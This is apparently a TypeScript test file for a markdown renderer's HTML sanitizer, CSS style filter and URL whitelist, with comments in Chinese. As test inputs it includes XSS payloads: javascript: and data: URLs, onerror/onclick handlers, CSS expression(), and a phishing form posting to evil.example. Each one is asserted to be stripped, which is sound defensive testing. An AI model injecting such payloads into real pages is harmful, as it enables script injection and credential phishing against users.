import { afterAll, beforeAll, describe, expect, it } from "bun:test";
import { Window } from "happy-dom";

import { safeHref } from "./safe-href";

/**
 * markdown 渲染输出净化（sanitize-html.ts）与 href 白名单（safe-href.ts）的
 * 安全回归测试。DOMPurify 需要 DOM：先装 happy-dom 全局再动态 import 被测模块
 * （dompurify 在模块加载时绑定全局 window）。
 */

let sanitizeMarkdownHtml: (value: string) => string;
let sanitizeStyleAttribute: (value: string) => string;

beforeAll(async () => {
  const window = new Window();
  Object.assign(globalThis, { window, document: window.document });
  ({ sanitizeMarkdownHtml, sanitizeStyleAttribute } = await import("./sanitize-html"));
});

afterAll(() => {
  // 不污染同进程内其他测试文件的环境判定。
  Reflect.deleteProperty(globalThis, "window");
  Reflect.deleteProperty(globalThis, "document");
});

describe("sanitizeMarkdownHtml（收紧配置）", () => {
  it("剥除 javascript:/data: 协议的 href", () => {
    const html = sanitizeMarkdownHtml(
      '<a href="javascript:alert(1)">x</a><a href="data:text/html;base64,PHNjcmlwdD4=">y</a>',
    );
    expect(html).not.toContain("javascript:");
    expect(html).not.toContain("data:text/html");
    // markdown 语法层的链接/图片 URL 一律先过 safeHref（见下），data: 不会到达 sanitize。
    // 裸 HTML 里 <img src="data:..."> 由 DOMPurify 默认放行（DATA_URI_TAGS）——
    // data: 在 img 上下文只渲染为裂图，不会作为文档执行，无利用面。
  });

  it("剥除 on* 事件处理器属性", () => {
    const html = sanitizeMarkdownHtml(
      '<img src="x" onerror="alert(1)"><div onclick="alert(2)">y</div>',
    );
    expect(html).not.toContain("onerror");
    expect(html).not.toContain("onclick");
  });

  // 注意：每个用例只放一个禁用标签。测试环境 happy-dom 的 NodeIterator 在
  // 实时 DOM 删除后会跳过后续兄弟节点，多个禁用标签并列时后面的会漏净化——
  // 这是 happy-dom 的保真度缺陷，真实浏览器（生产运行时）无此问题。
  for (const tag of ["form", "select", "textarea", "iframe", "object", "embed"]) {
    it(`禁用标签 <${tag}> 禁出（钓鱼表单/嵌入面）`, () => {
      const html = sanitizeMarkdownHtml(`<${tag} name="u">x</${tag}>`);
      expect(html).not.toContain(`<${tag}`);
    });
  }

  it("form 剥壳后子节点不外泄 action 属性", () => {
    const html = sanitizeMarkdownHtml(
      '<form action="https://evil.example/collect"><input name="u"></form>',
    );
    expect(html).not.toContain("<form");
    expect(html).not.toContain("evil.example");
  });

  it("input/button/svg 保留（任务清单 checkbox、代码块与图片折叠按钮、SVG 图标是内部依赖）", () => {
    const html = sanitizeMarkdownHtml(
      '<input disabled="" type="checkbox" checked="">' +
      '<button type="button" data-openwork-image-toggle="">展开</button>' +
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" onclick="alert(1)"><path d="m18 15-6-6-6 6"/></svg>',
    );
    expect(html).toContain("<input");
    expect(html).toContain('type="checkbox"');
    expect(html).toContain("<button");
    expect(html).toContain("data-openwork-image-toggle");
    expect(html).toContain("<svg");
    expect(html).toContain("<path");
    expect(html).not.toContain("onclick");
  });

  it("style 声明级二次校验：剥除 position/inset/z-index/url(，保留内部渲染声明", () => {
    const hostile = sanitizeMarkdownHtml(
      '<div style="position:fixed;inset:0;z-index:9999;background-color:url(javascript:x)">x</div>',
    );
    expect(hostile).not.toContain("position");
    expect(hostile).not.toContain("inset");
    expect(hostile).not.toContain("z-index");
    expect(hostile).not.toContain("url(");

    // 二次校验会按 "prop: value" 归一重写（分号/冒号后带空格）。
    // 注：裸 <td> 会被 HTML 解析器在 table 上下文外丢弃，text-align 用 span 验证。
    const internal = sanitizeMarkdownHtml(
      '<pre style="background-color:#fff;color:#24292e"><code><span style="color:#005cc5">k</span></code></pre>' +
      '<span style="text-align:center">c</span>' +
      '<div style="max-height:720px">b</div>' +
      '<span style="display:none">i</span>',
    );
    expect(internal).toContain("background-color: #fff");
    expect(internal).toContain("color: #005cc5");
    expect(internal).toContain("text-align: center");
    expect(internal).toContain("max-height: 720px");
    expect(internal).toContain("display: none");
  });
});

describe("sanitizeStyleAttribute", () => {
  it("白名单属性 + 值形态正则，逐条过滤", () => {
    expect(sanitizeStyleAttribute("color: #fff; position: fixed; font-style: italic"))
      .toBe("color: #fff; font-style: italic");
    expect(sanitizeStyleAttribute("")).toBe("");
    expect(sanitizeStyleAttribute("behavior: url(x.htc)")).toBe("");
    expect(sanitizeStyleAttribute("color: expression(alert(1))")).toBe("");
    expect(sanitizeStyleAttribute("max-height: 100px")).toBe("max-height: 100px");
    expect(sanitizeStyleAttribute("text-align: center")).toBe("text-align: center");
  });
});

describe("safeHref 白名单", () => {
  it("http/https/mailto 与锚点/相对路径放行", () => {
    expect(safeHref("https://example.com/a?b=1")).toBe("https://example.com/a?b=1");
    expect(safeHref("http://example.com")).toBe("http://example.com");
    expect(safeHref("mailto:a@b.c")).toBe("mailto:a@b.c");
    expect(safeHref("#anchor")).toBe("#anchor");
    expect(safeHref("/abs/path")).toBe("/abs/path");
    expect(safeHref("./rel")).toBe("./rel");
    expect(safeHref("../rel")).toBe("../rel");
  });

  it("javascript:/data:/vbscript: 与空串降级为 #", () => {
    expect(safeHref("javascript:alert(1)")).toBe("#");
    expect(safeHref("data:text/html;base64,PHNjcmlwdD4=")).toBe("#");
    expect(safeHref("vbscript:msgbox(1)")).toBe("#");
    expect(safeHref("")).toBe("#");
    expect(safeHref("   ")).toBe("#");
  });

  it("urlTransform 先生效再做白名单判定", () => {
    const transform = (href: string) => `https://cdn.example.com/${href}`;
    expect(safeHref("images/a.png", transform)).toBe("https://cdn.example.com/images/a.png");
    // transform 产物仍受白名单约束。
    const evil = () => "javascript:alert(1)";
    expect(safeHref("x", evil)).toBe("#");
  });

  it("退役的案例协议在有无 urlTransform 时均拒绝", () => {
    const caseUrl = "mobilework-case://0123456789abcdef0123456789abcdef/result_file/a.png";
    expect(safeHref(caseUrl, (href) => href)).toBe("#");
    expect(safeHref(caseUrl)).toBe("#");
  });
});
